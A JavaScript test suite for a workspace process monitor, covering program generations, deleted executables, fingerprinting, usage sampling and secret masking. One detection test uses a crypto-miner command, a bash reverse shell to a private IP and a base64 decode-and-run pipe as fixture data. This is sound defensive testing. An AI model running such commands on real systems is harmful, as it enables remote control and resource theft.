import assert from 'node:assert/strict';
import test from 'node:test';

import { createDetailsReader } from '../../cli/server/workspaceProcesses/detailsReader.mjs';
import { createRig, deferred, settle, sha256Of } from './workspaceProcessesKit.test.mjs';

async function started(options = {}) {
    const rig = createRig(options);
    rig.inventory.setPolicy({ revision: 1, off: [] }, { setBy: 't' });
    const agent = rig.addAgent('repo/alpha', { firstPid: 100 });
    await rig.open();
    return { rig, agent };
}

const mine = (rig, type, pid) => rig.of(type).filter((record) => (record.id?.pid ?? record.program?.pid) === pid);

for (const generation of [1, 2]) {
    test(`an in-flight generation ${generation} detail read is retried when mount proof changes`, async () => {
        const { rig, agent } = await started({ samplerOptions: { detailsDeadlineMs: 0 } });
        agent.spawn(150, { comm: 'steady', exe: '/usr/bin/steady', args: ['steady'] });
        if (generation === 2) {
            await rig.tick(1000);
            rig.proc.update(150, { startStack: '281474402784608', exe: '/usr/bin/second', args: ['second'] });
        }
        const gate = deferred();
        const original = rig.reader.openExecutable.bind(rig.reader);
        let heldHandle;
        rig.reader.openExecutable = async (request) => {
            const result = await original(request);
            if (request.pid === 150 && !heldHandle) {
                heldHandle = result.handle;
                await gate.promise;
            }
            return result;
        };
        rig.reader.setExecutable(150, { content: 'current-executable' });
        await rig.tick(1000);
        assert.ok(heldHandle);
        agent.container.mountRevision = 'new mount proof';
        rig.stamp = 'new registry';
        try {
            await rig.run(3000);
            const type = generation === 1 ? 'started' : 'changed';
            const published = () => mine(rig, type, 150).filter((record) => record.program?.gen === generation);
            assert.equal(published().length, 1);
            gate.resolve();
            await settle();
            assert.equal(published().length, 1);
            assert.ok(rig.reader.released.includes(heldHandle));
            assert.equal(mine(rig, 'fingerprint', 150).filter((record) => record.id.gen === generation
                && record.which === 'exe' && record.sha256 === sha256Of('current-executable')).length, 1);
            await rig.run(60_000);
            assert.ok(rig.of('usage').some((record) => record.samples.some(([pid, , gen]) => pid === 150 && gen === generation)));
            assert.ok(rig.of('snapshot').some((record) => record.programs.some((program) => program.pid === 150 && program.gen === generation)));
        } finally { gate.resolve(); }
    });
}

test('A27: after the first sighting a poll reads only the status line (and the namespace link of a new process); the rest is read every five seconds', async () => {
    const { rig, agent } = await started();
    agent.spawn(150, { comm: 'steady', exe: '/usr/bin/steady', args: ['steady'] });
    await rig.tick(1000);
    rig.reads.length = 0;
    await rig.tick(1000);
    await rig.tick(1000);
    const kinds = new Set(rig.reads.map((entry) => entry.split(':')[0]));
    assert.deepEqual([...kinds].sort(), ['list', 'stat'], 'only the pid list and one status line per process');
    rig.reads.length = 0;
    await rig.run(5000);
    const deep = rig.reads.filter((entry) => entry === 'cmdline:150' || entry === 'exe:150');
    assert.deepEqual(deep, ['cmdline:150', 'exe:150'], 'the command line and the executable link are read once in five seconds');
});

test('A27: a changed start-of-stack value is a replaced program: next generation, details re-read, changed with what executable, a second fingerprint', async () => {
    const { rig, agent } = await started();
    agent.spawn(150, { comm: 'sh', exe: '/bin/sh', args: ['sh', '-c', 'sleep 3; exec /tmp/second'] });
    rig.reader.setExecutable(150, { content: 'first-program' });
    await rig.tick(1000);
    assert.equal(mine(rig, 'started', 150).length, 1);
    rig.reader.setExecutable(150, { content: 'second-program' });
    rig.proc.update(150, { startStack: '281474402784608', exe: '/tmp/second', args: ['/tmp/second', '331'] });
    await rig.tick(1000);
    const changed = rig.of('changed').filter((record) => record.id.pid === 150);
    assert.equal(changed.length, 1);
    assert.deepEqual([changed[0].what, changed[0].id.gen, changed[0].program.exe.path, changed[0].program.cmd.text], ['executable', 2, '/tmp/second', '/tmp/second 331']);
    const fingerprints = mine(rig, 'fingerprint', 150).filter((record) => record.which === 'exe');
    assert.deepEqual(fingerprints.map((record) => [record.id.gen, record.sha256]), [[1, sha256Of('first-program')], [2, sha256Of('second-program')]]);
    assert.equal(rig.of('started').filter((record) => record.program.pid === 150).length, 1, 'still one program, one start');
});

test('A27: a program that rewrites its own arguments keeps its generation; the change is reported at most once per minute with a count', async () => {
    const { rig, agent } = await started();
    agent.spawn(150, { comm: 'liar', exe: '/tmp/liar', args: ['/tmp/liar', 'initial'] });
    rig.reader.setExecutable(150, { content: 'liar' });
    await rig.tick(1000);
    for (let second = 1; second <= 125; second += 1) {
        rig.proc.update(150, { args: ['/tmp/liar', `rewritten-${second}`] });
        await rig.tick(1000);
    }
    const changed = rig.of('changed').filter((record) => record.id.pid === 150);
    assert.ok(changed.length >= 2 && changed.length <= 3, `reported ${changed.length} times in about two minutes`);
    assert.ok(changed.every((record) => record.what === 'arguments' && record.id.gen === 1));
    for (let index = 1; index < changed.length; index += 1) assert.ok(changed[index].at - changed[index - 1].at >= 60_000, 'at most once per 60 seconds');
    assert.ok(changed.slice(1).every((record) => record.count > 1), 'later reports carry the number of rewrites since the last one');
    assert.match(changed.at(-1).program.cmd.text, /rewritten-/);
    assert.equal(rig.of('fingerprint').filter((record) => record.id.pid === 150 && record.which === 'exe').length, 1, 'no new fingerprint: the executable did not change');
});

test('A27: a link ending in (deleted) is confirmed through the reader within five seconds; a file merely named that way is not deleted', async () => {
    const { rig, agent } = await started();
    agent.spawn(150, { comm: 'gone', exe: '/tmp/gone', args: ['/tmp/gone'] });
    agent.spawn(151, { comm: 'named', exe: '/tmp/fake', args: ['/tmp/fake'] });
    await rig.tick(1000);
    rig.proc.update(150, { exe: '/tmp/gone (deleted)' });
    rig.reader.state.deleted = true;
    await rig.run(5000);
    const deleted = rig.of('changed').filter((record) => record.id.pid === 150);
    assert.equal(deleted.length, 1);
    assert.equal(deleted[0].program.exe.deleted, true);
    assert.equal(deleted[0].program.exe.path, '/tmp/gone', 'the path is shown without the marker');
    assert.equal(deleted[0].id.gen, 1, 'a deletion is not a replacement');
    assert.ok(rig.reader.calls.includes('confirmDeleted:/tmp/gone (deleted)'));
    rig.proc.update(151, { exe: '/tmp/fake (deleted)' });
    rig.reader.state.deleted = false;
    const callsBefore = rig.reader.calls.filter((call) => call.startsWith('confirmDeleted:')).length;
    await rig.run(15_000);
    const renamed = rig.of('changed').filter((record) => record.id.pid === 151);
    assert.equal(renamed.length, 1, 'the link now names another file: one change, and it is not a deletion');
    assert.deepEqual([renamed[0].program.exe.deleted, renamed[0].program.exe.path, renamed[0].program.exe.pathWithheld], [false, null, true], 'the helper said the file exists: not deleted; its name has a space, so the path is withheld');
    assert.equal(rig.reader.calls.filter((call) => call.startsWith('confirmDeleted:')).length, callsBefore + 1, 'confirmed once, not every five seconds');
    const snapshot = await (async () => { await rig.run(60_000); return rig.of('snapshot').flatMap((part) => part.programs).filter((program) => program.pid === 151).at(-1); })();
    assert.equal(snapshot.exe.deleted, false);
});

test('a program that exits before its details are read is reported as partial and never as started', async () => {
    const { rig, agent } = await started({ samplerOptions: { detailsDeadlineMs: 0 } });
    const gate = deferred();
    const original = rig.reader.openExecutable.bind(rig.reader);
    rig.reader.openExecutable = async (request) => { if (request.pid === 150) await gate.promise; return original(request); };
    agent.spawn(150, { comm: 'blink', exe: '/tmp/blink', args: ['/tmp/blink'] });
    await rig.tick(1000);
    rig.proc.remove(150);
    await rig.tick(1000);
    const exited = rig.of('exited').filter((record) => record.id.pid === 150);
    assert.deepEqual(exited.map((record) => record.partial), [true]);
    assert.equal(mine(rig, 'started', 150).length, 0);
    gate.resolve();
    await settle();
    const fingerprint = mine(rig, 'fingerprint', 150)[0];
    assert.equal(fingerprint.unavailable, 'exited-before-read');
});

test('a script that is gone before the helper opens it is reported as exited before read', async () => {
    const { rig, agent } = await started();
    agent.spawn(150, { comm: 'node', exe: '/usr/bin/node', args: ['node', '/tmp/quick.js'] });
    const original = rig.reader.openScript.bind(rig.reader);
    rig.reader.openScript = async () => { throw Object.assign(new Error('gone'), { code: 'exited' }); };
    await rig.tick(1000);
    const program = mine(rig, 'started', 150)[0].program;
    assert.equal(program.script.status, 'exited-before-read');
    assert.equal(mine(rig, 'fingerprint', 150).find((record) => record.which === 'script').unavailable, 'exited-before-read');
    rig.reader.openScript = original;
});

test('a reader that hangs does not stall the polls: the one-second rhythm continues and the program is announced when its details arrive', async () => {
    const { rig, agent } = await started({ samplerOptions: { detailsDeadlineMs: 0 } });
    const gate = deferred();
    const original = rig.reader.openExecutable.bind(rig.reader);
    rig.reader.openExecutable = async (request) => { if (request.pid === 150) await gate.promise; return original(request); };
    agent.spawn(150, { comm: 'slow', exe: '/tmp/slow', args: ['/tmp/slow'] });
    await rig.tick(1000);
    const usageBefore = rig.of('usage').length;
    await rig.run(10_000);
    assert.ok(rig.of('usage').length > usageBefore, 'usage records keep coming while the reader hangs');
    assert.equal(rig.inventory.status().completedPolls >= 11, true);
    assert.equal(mine(rig, 'started', 150).length, 0);
    gate.resolve();
    await settle();
    assert.equal(mine(rig, 'started', 150).length, 1);
});

test('usage is sent every ten seconds with cumulative CPU seconds and resident bytes per live program', async () => {
    const { rig, agent } = await started();
    agent.spawn(150, { comm: 'busy', exe: '/usr/bin/busy', args: ['busy'], utime: 250, stime: 50, rssPages: 100 });
    await rig.run(2000);
    rig.proc.update(150, { utime: 700, stime: 100 });
    await rig.run(10_000);
    const usage = rig.of('usage').filter((record) => record.samples.some((sample) => sample[0] === 150));
    assert.ok(usage.length >= 1);
    const sample = usage.at(-1).samples.find((entry) => entry[0] === 150);
    assert.deepEqual(sample, [150, 1500, 1, 8, 409_600]);
    const times = [...new Set(rig.of('usage').map((record) => record.sampledAt))];
    assert.ok(times.every((time, index) => index === 0 || time - times[index - 1] >= 10_000), 'one usage sample per ten seconds');
    assert.equal(new Set(rig.of('usage').map((record) => record.s)).size, rig.of('usage').length);
});

test('A6: no canary appears in any record, the replay buffer or a later snapshot, and the environment is never read', async () => {
    const { rig, agent } = await started();
    const canaries = ['CANARY-A', 'CANARY-B', 'CANARY-C', 'CANARY-D'];
    agent.spawn(150, { comm: 'tool', exe: '/usr/bin/mysql', args: ['mysql', `-p${canaries[0]}`, '-h', 'db'] });
    agent.spawn(151, { comm: 'tool', exe: '/usr/bin/curl', args: ['curl', '-H', `Authorization: Bearer ${canaries[1]}xxxxxxxx`, `https://user:${canaries[2]}@x.test/`] });
    agent.spawn(152, { comm: 'sh', exe: '/bin/sh', args: ['sh', '-c', `API_KEY=${canaries[3]} ./run`] });
    await rig.run(70_000);
    const everything = JSON.stringify(rig.records) + JSON.stringify(rig.inventory.sampler.log.records());
    for (const canary of canaries) assert.ok(!everything.includes(canary), canary);
    const replay = rig.subscribe({ cursor: `${rig.inventory.sampler.epoch}.0` });
    assert.ok(!JSON.stringify(replay.sink).includes('CANARY'));
    assert.ok(rig.reads.every((entry) => !/environ/.test(entry)));
    assert.ok(everything.includes('mysql -p***'));
});

test('A33: the stream carries the mining scheme, the remote-shell redirection and the decode-and-run signals from the raw command line', async () => {
    const { rig, agent } = await started();
    agent.spawn(150, { comm: 'xmrig', exe: '/tmp/xmrig', args: ['/tmp/xmrig', '-o', 'stratum+tcp://pool.example.test:3333'] });
    agent.spawn(151, { comm: 'bash', exe: '/bin/bash', args: ['bash', ...Array.from({ length: 70 }, (_, index) => `a${index}`), '-c', 'bash -i >& /dev/tcp/10.0.0.1/4444 0>&1'] });
    agent.spawn(152, { comm: 'sh', exe: '/bin/sh', args: ['sh', '-c', `echo ${'QUJD'.repeat(2000)} | base64 -d | sh`] });
    await rig.tick(1000);
    const program = (pid) => mine(rig, 'started', pid)[0].program;
    assert.deepEqual(program(150).signals.uriSchemes, ['stratum+tcp']);
    assert.equal(program(151).signals.devTcpRedirect, true);
    assert.equal(program(151).cmd.args, 73, 'no argument-count limit');
    assert.equal(program(152).signals.base64Decode && program(152).signals.pipeToShell, true);
    assert.equal(program(152).cmd.truncated, false, 'the inline text is replaced, so the projection is short');
});

test('the location of an executable and its script comes from the mount the reader reports', async () => {
    const { rig, agent } = await started();
    agent.spawn(150, { comm: 'node', exe: '/usr/bin/node', args: ['node', '/root/tool.js'] });
    rig.reader.setExecutable(150, { dirWorldWritable: true, mount: { id: 9, point: '/', fstype: 'fuse.fuse-overlayfs', readOnly: false } });
    rig.reader.setScript(150, '/root/tool.js', { content: 'x', mount: { id: 3, point: '/root', fstype: 'tmpfs', readOnly: false }, dirWorldWritable: true });
    await rig.tick(1000);
    const program = mine(rig, 'started', 150)[0].program;
    assert.deepEqual([program.exe.location, program.exe.dirWorldWritable, program.script.location, program.script.dirWorldWritable], ['agent-root', true, 'private-home', true]);
});

test('a reader that was not ready is tried again at the next five-second check; the location and fingerprint then arrive as a change', async () => {
    const { rig, agent } = await started();
    const original = rig.reader.openExecutable.bind(rig.reader);
    let failing = true;
    rig.reader.openExecutable = async (request) => {
        if (failing && request.pid === 150) throw Object.assign(new Error('not ready'), { code: 'reader-unavailable' });
        return original(request);
    };
    agent.spawn(150, { comm: 'late', exe: '/tmp/late', args: ['/tmp/late'] });
    rig.reader.setExecutable(150, { content: 'late-bytes' });
    await rig.tick(1000);
    const first = mine(rig, 'started', 150)[0].program;
    assert.equal(first.exe.location, 'other');
    assert.equal(rig.of('gap').some((record) => record.reason === 'degraded'), false, 'a failure that is tried again is not yet lost coverage');
    assert.deepEqual(mine(rig, 'fingerprint', 150), [], 'and it is not an answer: nothing is emitted for it');
    failing = false;
    await rig.run(6000);
    const changed = rig.of('changed').filter((record) => record.id.pid === 150);
    assert.equal(changed.length, 1);
    assert.equal(changed[0].program.exe.location, 'agent-root');
    assert.deepEqual(mine(rig, 'fingerprint', 150).map((record) => record.sha256), [sha256Of('late-bytes')], 'the only fingerprint record is the final one');
});

test('a deleted-program check the helper could not answer is asked again, not recorded as not deleted', async () => {
    const { rig, agent } = await started();
    agent.spawn(150, { comm: 'gone', exe: '/tmp/gone', args: ['/tmp/gone'] });
    await rig.tick(1000);
    rig.proc.update(150, { exe: '/tmp/gone (deleted)' });
    const original = rig.reader.confirmDeleted.bind(rig.reader);
    rig.reader.confirmDeleted = async () => { throw Object.assign(new Error('restarted'), { code: 'reader-restarted' }); };
    await rig.run(6000);
    assert.equal(rig.of('changed').filter((record) => record.id.pid === 150).length, 0);
    rig.reader.confirmDeleted = original;
    rig.reader.state.deleted = true;
    await rig.run(6000);
    assert.equal(rig.of('changed').filter((record) => record.id.pid === 150 && record.program.exe.deleted).length, 1);
});

test('A30: at most two scripts are opened at once, and at most one of them for one agent', async () => {
    const { rig, agent } = await started({ samplerOptions: { detailsDeadlineMs: 0 } });
    const other = rig.addAgent('repo/beta', { firstPid: 300 });
    const perOwner = new Map();
    let peakPerOwner = 0;
    const gate = deferred();
    let active = 0;
    let peak = 0;
    const original = rig.reader.openScript.bind(rig.reader);
    rig.reader.openScript = async (request) => {
        active += 1;
        perOwner.set(request.owner, (perOwner.get(request.owner) || 0) + 1);
        peak = Math.max(peak, active);
        peakPerOwner = Math.max(peakPerOwner, perOwner.get(request.owner));
        await gate.promise;
        active -= 1;
        perOwner.set(request.owner, perOwner.get(request.owner) - 1);
        return original(request);
    };
    for (let index = 0; index < 8; index += 1) {
        const target = index < 4 ? agent : other;
        target.spawn(160 + index, { comm: 'node', exe: '/usr/bin/node', args: ['node', `/code/s${index}.js`] });
        rig.reader.setScript(160 + index, `/code/s${index}.js`, { content: `s${index}` });
    }
    await rig.tick(1000);
    await settle();
    assert.equal(peak, 2);
    assert.equal(peakPerOwner, 1, 'one agent never has two scripts in the lanes');
    gate.resolve();
    await settle();
    assert.equal(rig.of('fingerprint').filter((record) => record.which === 'script' && record.sha256).length, 8, 'all of them are served in turn');
});

test('A24/A30: coverage lost to the queue or the byte budget is stated in the stream as a degraded gap, at most once per ten seconds per scope', async () => {
    const rig = createRig({ deps: { fingerprintLimits: { maxQueue: 2, bytesPerMinute: 100 } } });
    rig.inventory.setPolicy({ revision: 1, off: [] }, { setBy: 't' });
    const agent = rig.addAgent('repo/alpha', { firstPid: 100 });
    const gate = deferred();
    rig.reader.state.gate = gate;
    await rig.open();
    for (let index = 0; index < 6; index += 1) {
        agent.spawn(200 + index, { comm: 'job', exe: `/tmp/job${index}`, args: [`/tmp/job${index}`] });
        rig.reader.setExecutable(200 + index, { content: `job-${index}`, size: 40 });
    }
    await rig.tick(1000);
    const unavailable = rig.of('fingerprint').filter((record) => record.unavailable);
    assert.ok(unavailable.some((record) => record.unavailable === 'queue-full' || record.unavailable === 'budget'));
    assert.ok(unavailable.every((record) => record.reason.length > 0));
    const degraded = rig.of('gap').filter((record) => record.reason === 'degraded');
    assert.ok(degraded.length >= 1 && degraded.length <= 2, `${degraded.length} degraded gaps`);
    assert.ok(degraded.every((record) => record.scope === 'all' || record.scope === 'repo/alpha'));
    const count = degraded.length;
    await rig.tick(1000);
    assert.equal(rig.of('gap').filter((record) => record.reason === 'degraded').length, count, 'throttled');
    gate.resolve();
});

// ----- findings of the first live run -----

const everythingAbout = (rig, pid) => JSON.stringify(rig.records.filter((record) => JSON.stringify(record).includes(`"pid":${pid},`) || record.id?.pid === pid));

test('live 1a: a process that is gone when its namespace link is read has exited: no unknown gap, in no record, nothing of it read', async () => {
    const { rig, agent } = await started();
    agent.spawn(150, { comm: 'sleep', exe: '/usr/bin/sleep', args: ['sleep', '0.1'] });
    rig.proc.failRead(150, 'ns/pid', 'ENOENT');
    await rig.run(3000);
    assert.equal(rig.of('gap').some((record) => record.scope === 'unknown'), false, 'no unknown interval is opened for a process that no longer exists');
    assert.ok(!everythingAbout(rig, 150).includes('150'), 'it is in no record');
    assert.ok(!rig.reads.includes('cmdline:150'));
});

test('live 1b: negative control: a namespace link that cannot be read for another reason leaves the process unknown, with its gap', async () => {
    const { rig, agent } = await started();
    agent.spawn(150, { comm: 'locked', exe: '/usr/bin/locked', args: ['locked'] });
    rig.proc.failRead(150, 'ns/pid', 'EACCES');
    await rig.run(2000);
    assert.equal(rig.of('gap').some((record) => record.scope === 'unknown' && record.reason === 'monitoring-off'), true);
    assert.ok(!rig.reads.includes('cmdline:150'), 'an unknown process is not read');
    assert.ok(!everythingAbout(rig, 150).includes('150'));
});

test('live 1c: a known program that is replaced by a process which vanishes at once is reported exited once, with no unknown gap', async () => {
    const { rig, agent } = await started();
    agent.spawn(150, { comm: 'known', exe: '/usr/bin/known', args: ['known'] });
    await rig.run(2000);
    assert.equal(mine(rig, 'started', 150).length, 1);
    rig.proc.remove(150);
    rig.proc.add(150, { start: 99_999, ns: 'pid:[4026540001]', ppid: 100, comm: 'blink', exe: '/usr/bin/blink', args: ['blink'] });
    rig.proc.failRead(150, 'ns/pid', 'ENOENT');
    await rig.run(3000);
    assert.equal(rig.of('exited').filter((record) => record.id.pid === 150 && record.id.start === 1500).length, 1);
    assert.equal(rig.of('gap').some((record) => record.scope === 'unknown'), false);
    assert.equal(rig.records.filter((record) => record.id?.start === 99_999 || record.program?.start === 99_999).length, 0, 'the vanished process leaves no trace');
});

test('live 2a: a running file literally named with the suffix is announced as not deleted; its name has a space, so path and name are withheld', async () => {
    const { rig, agent } = await started();
    rig.reader.state.deleted = false;
    agent.spawn(150, { comm: 'sleep', exe: '/tmp/x (deleted)', args: ['/tmp/x (deleted)', '300'] });
    await rig.tick(1000);
    const program = mine(rig, 'started', 150)[0].program;
    assert.deepEqual([program.exe.path, program.exe.pathWithheld, program.exe.deleted, program.name], [null, true, false, '***']);
});

test('live 2b: a really deleted program is announced with the stripped path and deleted true', async () => {
    const { rig, agent } = await started();
    rig.reader.state.deleted = true;
    agent.spawn(150, { comm: 'sleep', exe: '/tmp/y (deleted)', args: ['/tmp/y', '300'] });
    await rig.tick(1000);
    const program = mine(rig, 'started', 150)[0].program;
    assert.deepEqual([program.exe.path, program.exe.deleted, program.name], ['/tmp/y', true, 'y']);
});

test('live 2c: the oddly named file that is deleted later is reported as a change with deleted true and the name it really had', async () => {
    const { rig, agent } = await started();
    rig.reader.state.deleted = false;
    agent.spawn(150, { comm: 'sleep', exe: '/tmp/x (deleted)', args: ['/tmp/x (deleted)', '300'] });
    await rig.run(7000);
    assert.equal(rig.of('changed').filter((record) => record.id.pid === 150).length, 0, 'nothing changes while it is merely named so');
    rig.proc.update(150, { exe: '/tmp/x (deleted) (deleted)' });
    rig.reader.state.deleted = true;
    await rig.run(6000);
    const changes = rig.of('changed').filter((record) => record.id.pid === 150);
    assert.equal(changes.length, 1);
    assert.deepEqual([changes[0].program.exe.deleted, changes[0].program.exe.path, changes[0].program.exe.pathWithheld], [true, null, true], 'deleted is still reported; the path is withheld');
});

test('live 2d: the interpreter is recognised by the real name: a file named "node (deleted)" that is not deleted is not node', async () => {
    const { rig, agent } = await started();
    rig.reader.state.deleted = false;
    agent.spawn(150, { comm: 'node', exe: '/usr/bin/node (deleted)', args: ['node', '/code/a.js'] });
    rig.reader.setScript(150, '/code/a.js', { content: 'a', mount: { id: 2, point: '/code', fstype: 'tmpfs', readOnly: true } });
    agent.spawn(151, { comm: 'node', exe: '/usr/bin/node (deleted)', args: ['node', '/code/b.js'] });
    rig.reader.setScript(151, '/code/b.js', { content: 'b', mount: { id: 2, point: '/code', fstype: 'tmpfs', readOnly: true } });
    await rig.tick(1000);
    for (const pid of [150, 151]) assert.equal(mine(rig, 'started', pid)[0].program.script.status, 'none');
    assert.ok(!rig.reader.calls.some((call) => call.startsWith('openScript:150')));
    rig.reader.state.deleted = true;
    agent.spawn(152, { comm: 'node', exe: '/usr/bin/node (deleted)', args: ['node', '/code/c.js'] });
    rig.reader.setScript(152, '/code/c.js', { content: 'c', mount: { id: 2, point: '/code', fstype: 'tmpfs', readOnly: true } });
    await rig.tick(1000);
    assert.equal(mine(rig, 'started', 152)[0].program.script.status, 'found', 'a really deleted node is still node');
});

test('live 2e: while the helper cannot say, the stripped path stays and the real one follows as a change once it answers', async () => {
    const { rig, agent } = await started();
    const original = rig.reader.confirmDeleted.bind(rig.reader);
    rig.reader.confirmDeleted = async () => { throw Object.assign(new Error('restarted'), { code: 'reader-restarted' }); };
    agent.spawn(150, { comm: 'sleep', exe: '/tmp/z (deleted)', args: ['/tmp/z (deleted)'] });
    await rig.tick(1000);
    assert.equal(mine(rig, 'started', 150)[0].program.exe.path, '/tmp/z');
    rig.reader.confirmDeleted = original;
    rig.reader.state.deleted = false;
    await rig.run(7000);
    const change = rig.of('changed').filter((record) => record.id.pid === 150);
    assert.equal(change.length, 1);
    assert.deepEqual([change[0].program.exe.path, change[0].program.exe.pathWithheld, change[0].program.exe.deleted], [null, true, false]);
});

// ----- the user id, and a status line that cannot be read -----

test('uid 8a: the user id is read once, noticed cheaply when it changes at the five-second check, and read again then', { timeout: 30_000 }, async () => {
    const { rig, agent } = await started();
    agent.spawn(150, { comm: 'drops', exe: '/usr/bin/drops', args: ['drops'] });
    await rig.run(7000);
    assert.equal(mine(rig, 'started', 150)[0].program.uid, 1000);
    rig.proc.resetOps();
    await rig.run(10_000);
    assert.equal((rig.proc.ops.syncBy.status || 0) + (rig.proc.ops.syncBy.uid_map || 0), 0, 'an unchanged user id is not read again');
    assert.ok(rig.proc.ops.syncBy.owner >= 1, 'one status call of the directory notices a change');
    rig.proc.update(150, { boxUid: 100003 });
    rig.proc.resetOps();
    await rig.run(6000);
    assert.equal(rig.proc.ops.syncBy.status, 1, 'and the real value is read once, then');
    await rig.run(60_000);
    const shown = rig.of('snapshot').flatMap((part) => part.programs).filter((program) => program.pid === 150).at(-1);
    assert.equal(shown.uid, 1003);
});

test('uid 8b: a program replaced in place has its user id read again', { timeout: 30_000 }, async () => {
    const { rig, agent } = await started();
    agent.spawn(150, { comm: 'sh', exe: '/bin/sh', args: ['sh'], startStack: '281474000000300' });
    await rig.tick(1000);
    rig.proc.update(150, { startStack: '281474000000400', exe: '/tmp/other', args: ['/tmp/other'], boxUid: 100005 });
    await rig.tick(1000);
    const change = rig.of('changed').filter((record) => record.id.pid === 150 && record.what === 'executable');
    assert.equal(change.length, 1);
    assert.equal(change[0].program.uid, 1005, 'the replacement runs as another user');
});

test('status 8c: a status line that cannot be read does not make the program exit: its last entry is kept and the poll is reported as degraded', { timeout: 30_000 }, async () => {
    const { rig, agent } = await started();
    agent.spawn(150, { comm: 'steady', exe: '/usr/bin/steady', args: ['steady'] });
    await rig.run(2000);
    rig.proc.failRead(150, 'stat', 'EACCES');
    await rig.run(4000);
    assert.deepEqual(rig.of('exited').filter((record) => record.id.pid === 150), [], 'no false exit');
    assert.ok(rig.of('gap').some((record) => record.reason === 'degraded' && record.scope === 'all' && /status/.test(record.detail || '')));
    rig.proc.clearFailure(150, 'stat');
    rig.proc.remove(150);
    await rig.run(2000);
    assert.equal(rig.of('exited').filter((record) => record.id.pid === 150).length, 1, 'a real exit is still reported, once');
});

test('late executable open after exit retains only handover state and adopts its handle', async () => {
    const { rig, agent } = await started({ samplerOptions: { detailsDeadlineMs: 0 } });
    const gate = deferred();
    const original = rig.reader.openExecutable.bind(rig.reader);
    let opened;
    rig.reader.openExecutable = async (request, ...rest) => {
        const info = await original(request, ...rest);
        if (request.pid === 150) { opened = info.handle; await gate.promise; }
        return info;
    };
    agent.spawn(150, { exe: '/tmp/late', args: ['/tmp/late'] });
    rig.reader.setExecutable(150, { content: 'late executable' });
    await rig.tick(1000);
    rig.proc.remove(150);
    await rig.tick(1000);
    gate.resolve();
    await settle();
    const prog = rig.inventory.sampler.findProgram(150, 1500);
    assert.equal(prog.files.exe.handleKey !== null, true);
    assert.equal(rig.inventory.sampler.fingerprints.heldEntry(prog.files.exe.handleKey).handle, opened);
    assert.equal(prog.exe.linkText, undefined);
    assert.equal(mine(rig, 'fingerprint', 150).find((x) => x.which === 'exe').sha256, sha256Of('late executable'));
});

test('same generation script change discards delayed old fingerprint and announces the new script', async () => {
    const { rig, agent } = await started();
    const gate = deferred();
    const original = rig.reader.fingerprint.bind(rig.reader);
    rig.reader.fingerprint = async (handle, ...rest) => {
        if (rig.reader.handles.get(handle)?.content.toString() === 'old script') await gate.promise;
        return original(handle, ...rest);
    };
    agent.spawn(150, { exe: '/usr/bin/node', args: ['node', '/code/old.js'] });
    rig.reader.setScript(150, '/code/old.js', { content: 'old script' });
    rig.reader.setScript(150, '/code/new.js', { content: 'new script' });
    await rig.tick(1000);
    rig.proc.update(150, { args: ['node', '/code/new.js'] });
    await rig.run(6000);
    gate.resolve();
    await settle();
    const answers = mine(rig, 'fingerprint', 150).filter((x) => x.which === 'script');
    assert.deepEqual(answers.map((x) => x.sha256), [sha256Of('new script')]);
    assert.ok(rig.of('changed').some((x) => x.id.pid === 150 && x.program.script.path === '/code/new.js'));
});

test('a delayed deleted confirmation cannot overwrite a replacement generation', async () => {
    const { rig, agent } = await started();
    const gate = deferred();
    const original = rig.reader.confirmDeleted.bind(rig.reader);
    let pending = false;
    rig.reader.confirmDeleted = async (...args) => { pending = true; await gate.promise; return original(...args); };
    agent.spawn(150, { exe: '/tmp/first', args: ['/tmp/first'] });
    await rig.tick(1000);
    rig.proc.update(150, { exe: '/tmp/first (deleted)' });
    await rig.run(6000);
    assert.equal(pending, true);
    rig.reader.setExecutable(150, { content: 'replacement' });
    rig.proc.update(150, { startStack: '281474402784608', exe: '/tmp/second', args: ['/tmp/second'] });
    await rig.tick(1000);
    gate.resolve();
    await settle();
    const prog = rig.inventory.sampler.findProgram(150, 1500);
    assert.equal(prog.gen, 2);
    assert.equal(prog.exe.path, '/tmp/second');
    assert.equal(prog.exe.deleted, false);
});

test('a late script failure keeps the original path masking decision after exit', async () => {
    const { rig, agent } = await started({ samplerOptions: { detailsDeadlineMs: 0 } });
    const gate = deferred();
    let pending = false;
    rig.reader.openScript = async () => {
        pending = true;
        await gate.promise;
        throw Object.assign(new Error('private marker CNRYMSG'), { code: 'permission' });
    };
    agent.spawn(150, { exe: '/usr/bin/node', args: ['node', '/code/private marker CNRYMSG.js'] });
    await rig.tick(1000);
    await settle();
    assert.equal(pending, true);
    rig.proc.remove(150);
    await rig.tick(1000);
    gate.resolve();
    await settle();
    const answer = mine(rig, 'fingerprint', 150).find((x) => x.which === 'script');
    assert.equal(answer.reason, 'permission');
    assert.equal(JSON.stringify(rig.records).includes('CNRYMSG'), false);
});

test('a refresh invalidated as its executable open resolves releases the returned descriptor exactly once', async () => {
    const opening = deferred();
    const released = [];
    let live = true;
    const reader = { openExecutable: () => opening.promise, release: (handle) => released.push(handle) };
    const details = createDetailsReader({ reader, isLive: () => live, deps: {} });
    const prog = { pid: 7, start: 70, gen: 1, startStack: '707', readerLabel: 'fixture', detailsVersion: 0,
        exe: { linkText: '/bin/tool' }, scriptChoice: { status: 'none' }, fileEpoch: { exe: 0, script: 0 } };
    const pending = details.readDetails(prog);
    opening.promise.then(() => { live = false; });
    opening.resolve({ handle: 'opened' });
    await pending;
    assert.deepEqual(released, ['opened']);
});
